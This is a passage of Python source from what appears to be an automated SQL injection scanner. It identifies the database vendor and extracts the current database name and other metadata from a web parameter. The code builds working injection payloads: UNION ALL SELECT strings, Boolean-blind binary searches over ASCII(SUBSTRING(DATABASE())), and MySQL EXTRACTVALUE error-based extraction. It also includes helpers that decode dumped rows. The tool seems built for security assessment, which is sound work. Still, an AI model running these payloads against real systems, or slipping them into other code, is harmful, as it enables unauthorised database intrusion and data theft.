        if vendor in _DBMS_DATABASE:
            database_expression = (
                "CONCAT('SWARM_DATABASE_BEGIN:',HEX(DATABASE()),':SWARM_DATABASE_END')"
                if vendor == "mysql" else _DBMS_DATABASE[vendor]
            )
            database_value = _mysql_metadata_union_value(
                selected, context, database_expression, union_column_count,
                quote_style=union_quote_style, expression_index=union_visible_columns[0],
            )
            database_values = []
            for repetition in (3, 4):
                database_observation = send(database_value, "enumeration", repetition)
                if vendor == "mysql":
                    database_name = _mysql_database_result_value(
                        database_observation, database_value
                    )
                else:
                    raw_database = _extract_marker_value(
                        database_observation, "SWARM_DATABASE:", database_value
                    )
                    database_name = (
                        " ".join(raw_database.split())[:128]
                        if raw_database is not None else None
                    )
                database_values.append(database_name)
            if (database_values[0] is not None
                    and database_values[0] == database_values[1]):
                database_name = database_values[0]
                enumeration_database = database_name
                enumeration_confirmed = True
                findings.append(_finding(url, parameter, f"Current database metadata exposed ({vendor})", "info", 80,
                    "The DBMS current-database expression returned a validated database identifier; no application tables or records were queried.",
                    {"method":"GET","detection":"dbms_database_metadata","technique":"current_database",
                     "dbms":vendor,"database_name":database_name,
                     "metadata_marker":"hex_delimited_result" if vendor == "mysql" else "named_result_marker",
                     "payload_values_stored":False}))
        if not enumeration_confirmed:
            enumeration_failure = (
                "The UNION shape was confirmed, but repeatable version/database metadata values were not returned outside reflected or error text."
            )
    else:
        enumeration_failure = (
            "No catalog UNION executor is registered for the identified DBMS profile; "
            "a verified Boolean current-database channel may still be used."
        )
    boolean_database_name: str | None = None
    boolean_extraction_attempted = False
    boolean_extraction_failure = ""
    request_counter = [0]
    if vendor == "mysql" and union_column_count is None and boolean_confirmed_pair and boolean_true_suffix:
        # A repeatable Boolean oracle can recover a bounded scalar metadata
        # value even when a shared parameter feeds incompatible UNION queries.
        # Every predicate is evaluated twice and must match the established
        # true/false response classes exactly.
        boolean_extraction_attempted = True
        true_hash = _digest(baseline, selected, selected + boolean_true_suffix)
        false_hash = boolean_false_hash
        request_counter = [0]
        budget_exhausted = [False]

        def boolean_predicate_result(predicate: str, repetition: int) -> bool | None:
            if request_counter[0] >= MAX_BOOLEAN_METADATA_REQUESTS:
                budget_exhausted[0] = True
                return None
            if "'1'='1" in boolean_true_suffix:
                suffix = boolean_true_suffix.replace("'1'='1", f"({predicate})", 1)
            elif '"1"="1"' in boolean_true_suffix:
                suffix = boolean_true_suffix.replace('"1"="1"', f"({predicate})", 1)
            elif "1=1" in boolean_true_suffix:
                suffix = boolean_true_suffix.replace("1=1", f"({predicate})", 1)
            else:
                return None
            # The original Boolean suffix deliberately leaves the application's
            # trailing quote to close its string literal. Replacing the literal
            # comparison with a parenthesized metadata predicate leaves that
            # quote dangling (e.g. ... AND (LENGTH(...))'). Terminate the
            # injected statement with a MySQL comment so both queries on
            # dual-query endpoints parse the predicate consistently.
            suffix += "-- "
            candidate = selected + suffix
            request_counter[0] += 1
            observed = send(candidate, "enumeration", repetition)
            if observed.status_code != baseline.status_code or _body_has_sql_error(
                observed.body.decode("utf-8", errors="replace")
            ):
                return None
            digest = _digest(observed, selected, candidate)
            if digest == true_hash:
                return True
            if false_hash is not None and digest == false_hash:
                return False
            return None

        def recover_integer(expression: str, low: int, high: int, counter: list[int]) -> int | None:
            while low < high:
                if budget_exhausted[0] or counter[0] + 2 > MAX_BOOLEAN_METADATA_REQUESTS:
                    budget_exhausted[0] = True
                    return None
                middle = (low + high) // 2
                outcomes = [
                    boolean_predicate_result(f"({expression})>{middle}", counter[0] + index + 1)
                    for index in (0, 1)
                ]
                if outcomes[0] is None or outcomes[0] != outcomes[1]:
                    return None
                if outcomes[0]:
                    low = middle + 1
                else:
                    high = middle
            return low

        # Verify that the selected Boolean syntax is actually evaluated in
        # this request path. A page that ignores predicates must not turn a
        # constant response into fabricated metadata.
        oracle_controls = [
            boolean_predicate_result("1=1", 1),
            boolean_predicate_result("1=1", 2),
            boolean_predicate_result("1=2", 3),
            boolean_predicate_result("1=2", 4),
        ]
        def predicate_twice(predicate: str, counter: list[int]) -> bool | None:
            if budget_exhausted[0] or counter[0] + 2 > MAX_BOOLEAN_METADATA_REQUESTS:
                budget_exhausted[0] = True
                return None
            first = boolean_predicate_result(predicate, request_counter[0] + 1)
            second = boolean_predicate_result(predicate, request_counter[0] + 1)
            return first if first is not None and first == second else None

        length = (
            recover_integer("LENGTH(DATABASE())", 0, 64, request_counter)
            if oracle_controls == [True, True, False, False] else None
        )
        length_over_limit = (
            predicate_twice("LENGTH(DATABASE())>64", request_counter)
            if length == 64 else False
        )
        recovered = []
        if length is not None and length_over_limit is False:
            for position in range(1, length + 1):
                expression = f"ASCII(SUBSTRING(DATABASE(),{position},1))"
                codepoint = recover_integer(expression, 32, 126, request_counter)
                below_ascii = predicate_twice(f"{expression}<32", request_counter)
                above_ascii = predicate_twice(f"{expression}>126", request_counter)
                if codepoint is None or below_ascii is not False or above_ascii is not False:
                    recovered = []
                    break
                recovered.append(chr(codepoint))
        if length is not None and len(recovered) == length and recovered and not budget_exhausted[0]:
            boolean_database_name = "".join(recovered)
            enumeration_attempted = True
            enumeration_confirmed = True
            enumeration_database = boolean_database_name
            findings.append(_finding(
                url, parameter, "Current database metadata exposed (mysql, Boolean-based)",
                "info", 80,
                "A bounded database identifier was recovered through repeatable Boolean response classes; no application records were queried.",
                {"method":"GET","detection":"dbms_database_metadata",
                 "technique":"boolean_blind_metadata","dbms":"mysql",
                 "database_name":boolean_database_name,"payload_values_stored":False},
            ))
        else:
            boolean_extraction_failure = (
                "Boolean metadata request budget exhausted before a complete database identifier was recovered."
                if budget_exhausted[0] else
                "Boolean oracle was confirmed, but repeatable scalar metadata predicates did not produce a complete database identifier."
            )
    elif vendor != "mysql" and boolean_confirmed_pair and boolean_true_suffix and boolean_false_suffix:
        # Reuse the shared Boolean oracle with registered DBMS scalar expressions.
        # The first profile passing repeatable predicate checks identifies the
        # dialect without relying on an exposed DBMS error message.
        boolean_extraction_attempted = True
        enumeration_attempted = True
        boolean_repetition = [0]

        def metadata_request(candidate_url: str) -> ScannerObservation:
            candidate_pairs = parse_qsl(
                urlsplit(candidate_url).query, keep_blank_values=True, max_num_fields=256
            )
            candidate_value = next(
                (value for name, value in candidate_pairs if name == parameter), None
            )
            if candidate_value is None:
                raise ValueError("Boolean metadata request lost the selected parameter.")
            request_counter[0] += 1
            observed = request(candidate_url)
            events.append({
                "technique": "enumeration", "parameter": parameter,
                "payload": candidate_value, "repetition": request_counter[0],
                "status": observed.status_code, "duration_ms": observed.duration_ms,
                "response_bytes": observed.response_bytes,
            })
            record_response(
                "enumeration", request_counter[0], observed, candidate_value,
                notify_payload=True, notify_probe=False,
            )
            return observed

        try:
            boolean_result = enumerate_boolean_current_database(
                url, parameter, metadata_request, baseline=baseline,
                boolean_true_suffix=boolean_true_suffix,
                boolean_false_suffix=boolean_false_suffix,
                probe_callback=probe_callback,
            )
            boolean_database_name = boolean_result.database_name
            profile_key = str(boolean_result.evidence[0].get("dbms_profile", ""))
            if profile_key not in _DBMS_VERSION:
                raise ValueError("Boolean metadata profile is not registered for assessment.")
            vendor = profile_key
            enumeration_confirmed = True
            enumeration_database = boolean_database_name
            findings.append(_finding(
                url, parameter,
                f"Current database metadata exposed ({profile_key}, Boolean-based)",
                "info", 80,
                "A bounded database identifier was recovered through repeatable, dialect-specific Boolean predicates; no application records were queried.",
                {"method": "GET", "detection": "dbms_database_metadata",
                 "technique": "boolean_blind_metadata", "dbms": profile_key,
                 "database_name": boolean_database_name, "payload_values_stored": False},
            ))
        except ValueError as exc:
            boolean_extraction_failure = str(exc)[:240]
    elif union_column_count is None and boolean_confirmed_pair:
        boolean_extraction_failure = (
            "Boolean metadata extraction requires a supported, registered DBMS scalar profile."
        )

    error_database_name: str | None = None
    error_extraction_attempted = False
    error_extraction_failure = ""
    if (
        vendor == "mysql" and union_column_count is None
        and boolean_database_name is None and error_marker_evaluated
    ):
        error_extraction_attempted = True
        error_expression = (
            "EXTRACTVALUE(1,CONCAT(0x7e,'SWARM_ERR_BEGIN:',HEX(DATABASE()),':SWARM_ERR_END'))"
        )
        if context.context in {"single_quoted_string", "unquoted_token"}:
            error_payload = selected + "' AND " + error_expression + "-- "
        elif context.context == "double_quoted_string":
            error_payload = selected + '" AND ' + error_expression + "-- "
        else:
            error_payload = selected + " AND " + error_expression
        error_values = []
        for repetition in (1, 2):
            observed = send(error_payload, "enumeration", repetition)
            error_values.append(
                _mysql_error_database_result_value(observed, error_payload)
            )
        if error_values[0] is not None and error_values[0] == error_values[1]:
            error_database_name = error_values[0]
            enumeration_attempted = True
            enumeration_confirmed = True
            enumeration_database = error_database_name
            findings.append(_finding(
                url, parameter, "Current database metadata exposed (mysql, error-based)",
                "info", 80,
                "A bounded database identifier was recovered from repeatable MySQL XPATH expression errors; no application records were queried.",
                {"method":"GET","detection":"dbms_database_metadata",
                 "technique":"error_based_metadata","dbms":"mysql",
                 "database_name":error_database_name,"payload_values_stored":False},
            ))
        else:
            error_extraction_failure = (
                "MySQL XPATH errors were observed, but a repeatable, bounded database identifier was not recovered."
            )

    # Keep metadata-channel results separate: current-database extraction can
    # use UNION, Boolean, or verified MySQL XPATH errors. Schema/table/column
    # enumeration still requires a verified UNION result shape.
    if union_column_count is None and not enumeration_confirmed:
        enumeration_attempted = boolean_extraction_attempted
        enumeration_confirmed = False
        enumeration_version = None
        enumeration_database = None
        enumeration_failure = boolean_extraction_failure or error_extraction_failure or (
            "Not attempted: injection was detected, but no supported metadata "
            "extraction channel is established. UNION-based extraction is unavailable."
        )

    techniques.append("enumeration")
    finish_technique(
        "enumeration",
        "confirmed" if enumeration_confirmed else
        "inconclusive" if (
            (enumeration_attempted and "enumeration" in filtered_techniques)
            or (boolean_extraction_attempted and not enumeration_confirmed)
        ) else
        "skipped" if not enumeration_attempted else "negative",
        "" if enumeration_confirmed else enumeration_failure,
        version_banner=enumeration_version,
        database_name=enumeration_database,
        boolean_metadata_request_budget=(MAX_BOOLEAN_METADATA_REQUESTS if boolean_extraction_attempted else 0),
        boolean_metadata_requests_used=(request_counter[0] if boolean_extraction_attempted else 0),
        error_metadata_requests_used=(2 if error_extraction_attempted else 0),
    )

    if filtered_statuses:
        techniques.append("request_filter_interference")
        events.append({
            "technique": "request_filter_interference",
            "statuses": sorted(filtered_statuses),
            "note": "One or more SQLi probes received a common filtering or rate-limit status; negative results are inconclusive.",
        })

    fingerprint_vendor = vendor or candidate_vendor
    vendor_signatures = {
        signal.signature for signal in (*base_signals, *new_signals.values())
        if fingerprint_vendor and signal.vendor == fingerprint_vendor
    }
    fingerprint_confidence = (
        "identified" if boolean_database_name is not None
        else "probable" if len(vendor_signatures) >= 2
        else "possible" if len(vendor_signatures) == 1
        else "low" if base_vendors
        else "unknown"
    )

    report_techniques: dict[str, dict] = {}
    total_requests = 0
    for name, record in technique_records.items():
        if name == "request_filter_interference":
            continue
        item = {
            "status": record["status"],
            "requests": record["requests"],
            "statuses": sorted(record["statuses"]),
            "response_bytes": _statistics_summary(record["response_bytes"]),
            "duration_ms": _statistics_summary(record["durations_ms"]),
            "failure_reasons": list(record["failure_reasons"]),
            "failure_reason": "; ".join(record["failure_reasons"]),
        }
        item.update(record["details"])
        report_techniques[name] = item
        total_requests += record["requests"]
    duration_ms = max(0, int(round((time.monotonic() - started_at) * 1000)))
    detections = []
    for finding in findings:
        try:
            detections.append(json.loads(finding.evidence_json).get("detection"))
        except (TypeError, ValueError):
            pass
    confirming_detections = {
        "active_boolean_differential", "active_time_delay", "active_union_marker",
        "mysql_stacked_constant_marker", "dbms_version_metadata", "dbms_database_metadata",
    }
    if any(detection in confirming_detections for detection in detections):
        final_status = "confirmed"
    elif "active_error_signal" in detections or filtered_statuses:
        final_status = "inconclusive"
    else:
        final_status = "negative"
    severity_rank = {"info": 0, "low": 1, "medium": 2, "high": 3, "critical": 4}
    final_severity = (
        max((finding.severity for finding in findings), key=lambda value: severity_rank.get(value, -1))
        if findings else "none"
    )
    final_confidence = max((finding.confidence for finding in findings), default=0)
    from swarm.engines.sql.metadata_channels import channel_assessment, channel_report

    union_valid_results = (
        int(enumeration_version is not None)
        + int(enumeration_database is not None and boolean_database_name is None)
    )
    channel_assessments = [
        channel_assessment(
            "error",
            tested=error_marker_evaluated or error_extraction_attempted,
            supported=vendor == "mysql",
            verification_passed=error_database_name is not None,
            independent_result=error_database_name is not None,
            valid_result_count=int(error_database_name is not None),
            reason=error_extraction_failure or (
                "MySQL XPATH metadata extraction is unavailable for this response context."
                if vendor != "mysql" else ""
            ),
        ),
        channel_assessment(
            "boolean",
            tested=boolean_confirmed_pair is not None,
            supported=vendor in _DBMS_VERSION,
            verification_passed=boolean_database_name is not None,
            independent_result=boolean_database_name is not None,
            valid_result_count=int(boolean_database_name is not None),
            reason=boolean_extraction_failure,
        ),
        channel_assessment(
            "union",
            tested=technique_records.get("union", {}).get("requests", 0) > 0,
            supported=True,
            verification_passed=union_column_count is not None,
            independent_result=enumeration_confirmed and boolean_database_name is None,
            valid_result_count=union_valid_results,
            reason=enumeration_failure,
        ),
        channel_assessment(
            "time", tested=True, supported=False,
            reason="Time-based detection is not a metadata extraction channel.",
        ),
    ]
    extraction_channels = channel_report(channel_assessments)

    endpoint = urlsplit(url)
    report = {
        "method": "GET",
        "endpoint": urlunsplit((endpoint.scheme, endpoint.netloc, endpoint.path or "/", "", "")),
        "parameter": parameter,
        "context": context.context,
        "dbms": fingerprint_vendor or "Not identified",
        "dbms_confidence": fingerprint_confidence,
        "techniques_run": list(techniques),
        "techniques": report_techniques,
        "extraction_channels": extraction_channels,
        "requests": total_requests,
        "duration_ms": duration_ms,
        "union": (
            {
                "column_count": union_column_count,
                "visible_columns": [index + 1 for index in union_visible_columns],
                "quote_style": union_quote_style,
            }
            if union_column_count is not None else None
        ),
        "enumeration": {
            "attempted": enumeration_attempted,
            "confirmed": enumeration_confirmed,
            "version_banner": enumeration_version,
            "database_name": enumeration_database,
            "failure_reason": enumeration_failure,
        },
        "filter_interference": {
            "statuses": sorted(filtered_statuses),
            "techniques": sorted(filtered_techniques),
        } if filtered_statuses else None,
        "final_status": final_status,
        "confidence": final_confidence,
        "severity": final_severity,
        "finding_count": len(findings),
        "failure_reasons": [
            f"{name}: {item['failure_reason']}"
            for name, item in report_techniques.items()
            if item["failure_reason"]
        ],
    }
    return SqlAssessmentResult(
        tuple(findings), fingerprint_vendor or "Not identified",
        fingerprint_confidence, tuple(techniques), tuple(events), report=report,
    )


@dataclass(frozen=True, slots=True)
class SqlMetadataResult:
    """Bounded, validated DBMS metadata result; never contains application rows."""

    database_name: str
    schemas: tuple[str, ...]
    tables: tuple[str, ...]
    columns: tuple[tuple[str, str], ...]
    evidence: tuple[dict, ...]
    extraction_mode: str = "union"


# Backwards-compatible name for existing MySQL-specific call sites. New DBMS
# adapters should return the DBMS-neutral SqlMetadataResult type.
MySQLMetadataResult = SqlMetadataResult


def _mysql_default_quote_style(context: SqlParameterContext) -> str:
    if context.context == "numeric":
        return "numeric"
    if context.context == "double_quoted_string":
        return "double"
    return "single"


def _mysql_union_quote_styles(context: SqlParameterContext) -> tuple[str, ...]:
    if context.context == "numeric":
        # Numeric-looking parameters are frequently compared as quoted strings
        # by PHP applications (the supplied sqlmap example is exactly this case).
        return ("single", "numeric", "double")
    if context.context == "double_quoted_string":
        return ("double", "single")
    return ("single", "double")


def _mysql_metadata_union_value(
    selected: str, context: SqlParameterContext, expression: str | tuple[str, ...],
    union_columns: int, *, quote_style: str | None = None, expression_index: int = 0,
) -> str:
    if not 1 <= union_columns <= MAX_UNION_COLUMNS:
        raise ValueError("UNION column count is outside the supported bound.")
    style = quote_style or _mysql_default_quote_style(context)
    # Suppress the original query row before UNION ALL. Applications that
    # render only the first result row will otherwise display the original
    # record and hide the UNION canary row, even though the injected query
    # is valid. A false predicate keeps the original SELECT valid while
    # returning no rows before the UNION result.
    if style == "single":
        prefix = selected + "' AND 1=2 UNION ALL SELECT "
    elif style == "double":
        prefix = selected + '" AND 1=2 UNION ALL SELECT '
    elif style == "numeric":
        prefix = selected + " AND 1=2 UNION ALL SELECT "
    else:
        raise ValueError("Unsupported MySQL parameter quoting context.")
    if isinstance(expression, tuple):
        if len(expression) != union_columns or any(not isinstance(item, str) for item in expression):
            raise ValueError("UNION expression count does not match the discovered shape.")
        expressions = expression
    else:
        if not isinstance(expression_index, int) or isinstance(expression_index, bool) or not 0 <= expression_index < union_columns:
            raise ValueError("UNION result column is outside the discovered shape.")
        values = ["NULL"] * union_columns
        values[expression_index] = expression
        expressions = tuple(values)
    return prefix + ",".join(expressions) + "-- "


def _discover_mysql_union_shape(
    selected: str, context: SqlParameterContext,
    request_value: Callable[[str], ScannerObservation],
    report: Callable[[str, int, ScannerObservation], None] | None = None,
    baseline: ScannerObservation | None = None,
) -> tuple[int, tuple[int, ...], str] | None:
    """Find a repeatable UNION width and rendered result columns using canaries only."""
    repetition = 0
    baseline_body = baseline.body.decode("utf-8", errors="replace") if baseline else ""
    for quote_style in _mysql_union_quote_styles(context):
        for count in range(1, MAX_UNION_COLUMNS + 1):
            markers = (_MARKER, *(f"SWARM_UCOL_{index:02d}_7F3A91" for index in range(2, count + 1)))
            if any(marker in baseline_body for marker in markers):
                continue
            # Plain string canaries avoid forcing a collation on original
            # columns while still distinguishing each rendered result column.
            expressions = tuple(f"'{marker}'" for marker in markers)
            payload = _mysql_metadata_union_value(
                selected, context, expressions, count, quote_style=quote_style
            )
            first = request_value(payload)
            repetition += 1
            if report is not None:
                report(payload, repetition, first)
            visible = tuple(
                index for index, marker in enumerate(markers)
                if _union_marker_is_query_result(first, payload, marker)
            )
            if not visible:
                continue
            second = request_value(payload)
            repetition += 1
            if report is not None:
                report(payload, repetition, second)
            confirmed = tuple(
                index for index, marker in enumerate(markers)
                if _union_marker_is_query_result(second, payload, marker)
            )
            if first.status_code == second.status_code and visible == confirmed:
                return count, visible, quote_style
    return None


def _mysql_metadata_value(
    observation: ScannerObservation, marker: str, submitted_value: str
) -> str | None:
    """Extract a unique result marker from a non-error, non-reflected response."""
    return _extract_marker_value(observation, marker, submitted_value)


def _mysql_dump_result_value(
    observation: ScannerObservation, submitted_value: str,
) -> str | None:
    """Extract dump markers even when HTML templates split them across elements."""
    if not 200 <= observation.status_code < 300:
        return None
    from html import unescape

    body = unescape(observation.body.decode("utf-8", errors="replace"))
    if _body_has_sql_error(body):
        return None
    # Strip HTML tags before marker matching: real templates can split either
    # sentinel across adjacent spans/cells, even when the marker value itself
    # is rendered correctly by the database.
    body = re.sub(r"<[^>]*>", "", body)
    body = _strip_reflected_value(body, submitted_value)
    # Templates and output filters sometimes insert whitespace between marker
    # fragments or within the hexadecimal scalar. Normalize only after removing
    # HTML and reflected request text so split markers remain recoverable.
    body = re.sub(r"\s+", "", body)
    matches = re.findall(
        r"SWARM_DUMP_BEGIN:(.*?):SWARM_DUMP_END", body, re.I | re.S
    )
    if not matches:
        return None
    # Some applications render the same query result in more than one template
    # location. Accept duplicate rendering only when every recovered value is
    # byte-for-byte identical after normalization; conflicting values remain
    # ambiguous and are rejected.
    normalized_matches = {
        "".join(unescape(match).split()) for match in matches
    }
    if len(normalized_matches) != 1:
        return None
    value = normalized_matches.pop()
    if value == "NO_ROW":
        return value
    if len(value) > 262144 or not (
        re.fullmatch(r"(?:N|V[0-9a-fA-F]*)(?::(?:N|V[0-9a-fA-F]*))*", value)
        or re.fullmatch(r"(?:[0-9a-fA-F]{2})+", value)
    ):
        return None
    return value



def _decode_mysql_dump_fields(encoded: str, column_count: int) -> tuple[str, ...]:
    """Decode independently hex-encoded MySQL columns without delimiter collisions."""
    if re.fullmatch(r"(?:[0-9a-fA-F]{2})+", encoded):
        try:
            legacy_fields = bytes.fromhex(encoded).decode("utf-8").split("\x1f")
        except (ValueError, UnicodeDecodeError) as exc:
            raise ValueError("Legacy dump row could not be decoded safely.") from exc
        if len(legacy_fields) != column_count:
            raise ValueError("Dump row shape was invalid: encoded column count did not match selection.")
        return tuple(legacy_fields)
    tokens = encoded.split(":")
    if len(tokens) != column_count:
        raise ValueError("Dump row shape was invalid: encoded column count did not match selection.")
    fields: list[str] = []
    for token in tokens:
        if token == "N":
            fields.append("[NULL]")
            continue
        if not token.startswith("V") or not re.fullmatch(r"(?:[0-9a-fA-F]{2})*", token[1:]):
            raise ValueError("Dump row contained a malformed column token.")
        raw_hex = token[1:]
        if len(raw_hex) > 131072:
            raise ValueError("Dump row field exceeded the 65536-byte safety limit.")
        raw = bytes.fromhex(raw_hex)
        try:
            value = raw.decode("utf-8")
        except UnicodeDecodeError:
            value = "0x" + raw.hex().upper()
        fields.append(value)
    return tuple(fields)


def _mysql_database_result_value(
    observation: ScannerObservation, submitted_value: str,
) -> str | None:
    """Read a hex-encoded DATABASE() result, never a reflected SQL fragment."""
    raw = _mysql_metadata_value(observation, "SWARM_DATABASE_BEGIN:", submitted_value)
    if raw is None:
        return None
    raw = raw.split(":SWARM_DATABASE_END", 1)[0]
    if not re.fullmatch(r"(?:[0-9a-fA-F]{2}){1,64}", raw):
        return None
    try:
        value = bytes.fromhex(raw).decode("utf-8")
    except (ValueError, UnicodeDecodeError):
        return None
    if not value or len(value) > 64 or any(ord(char) < 32 for char in value):
        return None
    return value


def _decode_mysql_hex_list(raw: str, limit: int) -> tuple[str, ...]:
    values = []
    for token in raw.split(",")[:limit]:
        if not token or len(token) > 1024 or not re.fullmatch(r"(?:[0-9a-fA-F]{2})+", token):
            continue
        try:
            value = bytes.fromhex(token).decode("utf-8")
        except (ValueError, UnicodeDecodeError):
            continue
        if value:
            values.append(value[:128])
    return tuple(dict.fromkeys(values))


def _verify_mysql_union_columns(
    url: str, parameter: str, selected: str, context: SqlParameterContext, union_columns: int,
    request: Callable[[str], ScannerObservation], report: Callable[[str, int, ScannerObservation], None],
    *, quote_style: str | None = None,
) -> tuple[int, ...]:
    """Reconfirm UNION width and rediscover rendered columns with repeatable canaries."""
    if not isinstance(union_columns, int) or isinstance(union_columns, bool) or not 1 <= union_columns <= MAX_UNION_COLUMNS:
        raise ValueError("UNION column count is outside the supported bound.")
    markers = (_MARKER, *(f"SWARM_UCOL_{index:02d}_7F3A91" for index in range(2, union_columns + 1)))
    payload = _mysql_metadata_union_value(
        selected, context, tuple(f"'{marker}'" for marker in markers), union_columns,
        quote_style=quote_style or _mysql_default_quote_style(context),
    )
    visible_sets = []
    observations = []
    for repetition in (1, 2):
        observation = request(_make_url(url, parameter, payload))
        report(payload, repetition, observation)
        observations.append(observation)
        visible_sets.append(tuple(
            index for index, marker in enumerate(markers)
            if _union_marker_is_query_result(observation, payload, marker)
        ))
    if not visible_sets[0] or visible_sets[0] != visible_sets[1]:
        raise ValueError("Persisted UNION result shape did not pass repeatable worker-side verification.")
    if observations[0].status_code != observations[1].status_code:
        raise ValueError("UNION result shape responses were not consistent.")
    return visible_sets[0]


def enumerate_mysql_metadata(
    url: str, parameter: str, request: Callable[[str], ScannerObservation], *,
    union_columns: int | None = None, union_quote_style: str | None = None,
    database_name: str | None = None, table_name: str | None = None,
    payload_callback: Callable[[str, str, int, int], None] | None = None,
    probe_callback: Callable[[dict], None] | None = None,
    include_schemas: bool = True, include_tables: bool = True,
    baseline: ScannerObservation | None = None,
    boolean_true_suffix: str | None = None,
    boolean_false_suffix: str | None = None,
) -> MySQLMetadataResult:
    """Automatically infer a usable UNION shape and enumerate bounded MySQL metadata."""
    if table_name is not None and (
        not isinstance(table_name, str) or not table_name or len(table_name.encode("utf-8")) > 64
    ):
        raise ValueError("Select a valid table name before column enumeration.")
    pairs = parse_qsl(urlsplit(url).query, keep_blank_values=True, max_num_fields=256)
    selected = next((value for name, value in pairs if name == parameter), None)
    if selected is None:
        raise ValueError("Selected parameter is absent from URL.")
    context = classify_parameter_context(parameter, selected)
    if union_columns is not None and (
        not isinstance(union_columns, int) or isinstance(union_columns, bool)
        or not 1 <= union_columns <= MAX_UNION_COLUMNS
    ):
        raise ValueError("UNION column count is outside the supported bound.")

    def report(value: str, repetition: int, observation: ScannerObservation) -> None:
        if payload_callback is not None:
            payload_callback("enumeration", value, repetition, observation.status_code)
        if probe_callback is not None:
            outcome, failure_reason, _has_error = _probe_characteristics(observation, value)
            probe_callback({
                "phase": "probe",
                "technique": "enumeration",
                "repetition": repetition,
                "status": observation.status_code,
                "duration_ms": observation.duration_ms,
                "response_bytes": observation.response_bytes,
                "outcome": outcome,
                "failure_reason": failure_reason[:240],
            })

    quote_style = union_quote_style or _mysql_default_quote_style(context)
    if quote_style not in {"single", "double", "numeric"}:
        raise ValueError("Persisted UNION quote style is invalid.")
    visible_columns = (0,)
    boolean_mode = union_columns is None and bool(boolean_true_suffix and boolean_false_suffix)
    if union_columns is None and not boolean_mode:
        shape = _discover_mysql_union_shape(
            selected, context,
            lambda value: request(_make_url(url, parameter, value)),
            report, baseline,
        )
        if shape is None:
            raise ValueError(
                "No repeatable UNION result was found across 1–20 columns and supported quoting contexts."
            )
        union_columns, visible_columns, quote_style = shape
    if not boolean_mode:
        if not isinstance(union_columns, int) or isinstance(union_columns, bool) or not 1 <= union_columns <= MAX_UNION_COLUMNS:
            raise ValueError("No repeatable UNION query result was verified; metadata enumeration is inconclusive.")
        visible_columns = _verify_mysql_union_columns(
            url, parameter, selected, context, union_columns,
            request, report, quote_style=quote_style,
        )
    result_column = visible_columns[0]

    boolean_requests = 0
    boolean_budget_exhausted = False
    boolean_true_hash = None
    boolean_false_hash = None
    if boolean_mode:
        if baseline is None:
            raise ValueError("Boolean metadata extraction requires the verified assessment baseline.")
        if (not isinstance(boolean_true_suffix, str) or not isinstance(boolean_false_suffix, str)
                or len(boolean_true_suffix) > 96 or len(boolean_false_suffix) > 96
                or any(ord(ch) < 0x20 for ch in boolean_true_suffix + boolean_false_suffix)):
            raise ValueError("Persisted Boolean verification syntax is invalid.")
        allowed_pairs = {(true_suffix, false_suffix) for _name, true_suffix, false_suffix in _boolean_pairs(context, "mysql")}
        if (boolean_true_suffix, boolean_false_suffix) not in allowed_pairs:
            raise ValueError("Persisted Boolean syntax does not match a supported assessment predicate pair.")
        # Recheck the exact true/false syntax against this worker's fresh baseline.
        baseline_hash = _digest(baseline, selected, selected)
        control_hashes = []
        for suffix in (boolean_true_suffix, boolean_true_suffix, boolean_false_suffix, boolean_false_suffix):
            candidate = selected + suffix
            observation = request(_make_url(url, parameter, candidate))
            boolean_requests += 1
            report(candidate, boolean_requests, observation)
            if observation.status_code != baseline.status_code or _body_has_sql_error(
                observation.body.decode("utf-8", errors="replace")
            ):
                raise ValueError("Persisted Boolean response classes did not pass repeatable worker-side verification.")
            control_hashes.append(_digest(observation, selected, candidate))
        if (
            control_hashes[0] != baseline_hash or control_hashes[1] != baseline_hash
            or control_hashes[2] != control_hashes[3] or control_hashes[2] == baseline_hash
        ):
            raise ValueError("Persisted Boolean response classes did not pass repeatable worker-side verification.")
        boolean_true_hash = baseline_hash
        boolean_false_hash = control_hashes[2]

    def boolean_predicate_result(predicate: str) -> bool | None:
        nonlocal boolean_requests, boolean_budget_exhausted
        if boolean_requests >= MAX_BOOLEAN_EXPLORER_REQUESTS:
            boolean_budget_exhausted = True
            return None
        true_literal = next((literal for literal in (
            "'1'='1", '"1"="1', "CAST(1 AS SIGNED)=1", "(SELECT 1)=1", "1=1",
        ) if literal in boolean_true_suffix), None)
        if true_literal is None:
            raise ValueError("Verified Boolean assessment syntax cannot accept metadata predicates.")
        suffix = boolean_true_suffix.replace(true_literal, f"({predicate})", 1) + "-- "
        candidate = selected + suffix
        observation = request(_make_url(url, parameter, candidate))
        boolean_requests += 1
        report(candidate, boolean_requests, observation)
        if observation.status_code != baseline.status_code or _body_has_sql_error(
            observation.body.decode("utf-8", errors="replace")
        ):
            return None
        digest = _digest(observation, selected, candidate)
        if digest == boolean_true_hash:
            return True
        if digest == boolean_false_hash:
            return False
        return None

    def boolean_predicate_twice(predicate: str) -> bool | None:
        first = boolean_predicate_result(predicate)
        second = boolean_predicate_result(predicate)
        return first if first is not None and first == second else None

    def extract_boolean_scalar(expression: str, max_length: int = 4096) -> str:
        length = 0
        low, high = 0, max_length
        while low < high:
            middle = (low + high) // 2
            outcome = boolean_predicate_twice(f"LENGTH(COALESCE(({expression}),''))>{middle}")
            if outcome is None:
                raise ValueError("Boolean metadata length predicate was not repeatable or exceeded its request budget.")
            if outcome:
                low = middle + 1
            else:
                high = middle
        length = low
        if length == max_length:
            overflow = boolean_predicate_twice(f"LENGTH(COALESCE(({expression}),''))>{max_length}")
            if overflow is not False:
                raise ValueError("Boolean metadata result exceeded the configured length bound.")
        if length > max_length:
            raise ValueError("Boolean metadata result exceeded the configured length bound.")
        chars = []
        for position in range(1, length + 1):
            char_expr = f"ASCII(SUBSTRING(({expression}),{position},1))"
            low, high = 32, 126
            while low < high:
                middle = (low + high) // 2
                outcome = boolean_predicate_twice(f"({char_expr})>{middle}")
                if outcome is None:
                    raise ValueError("Boolean metadata character predicate was not repeatable or exceeded its request budget.")
                if outcome:
                    low = middle + 1
                else:
                    high = middle
            below = boolean_predicate_twice(f"({char_expr})<32")
            above = boolean_predicate_twice(f"({char_expr})>126")
            if below is not False or above is not False:
                raise ValueError("Boolean metadata character fell outside the supported printable ASCII range.")
            chars.append(chr(low))
        if boolean_budget_exhausted:
            raise ValueError("Boolean metadata request budget exhausted before extraction completed.")
        return "".join(chars)

    def run_query(label: str, marker: str, expression: str, repetition: int) -> str:
        if boolean_mode:
            raw = extract_boolean_scalar(expression, 192)
            if not raw.startswith(marker):
                raise ValueError(f"MySQL {label} metadata marker was not validated.")
            return raw[len(marker):]
        value = _mysql_metadata_union_value(
            selected, context, expression, union_columns,
            quote_style=quote_style, expression_index=result_column,
        )
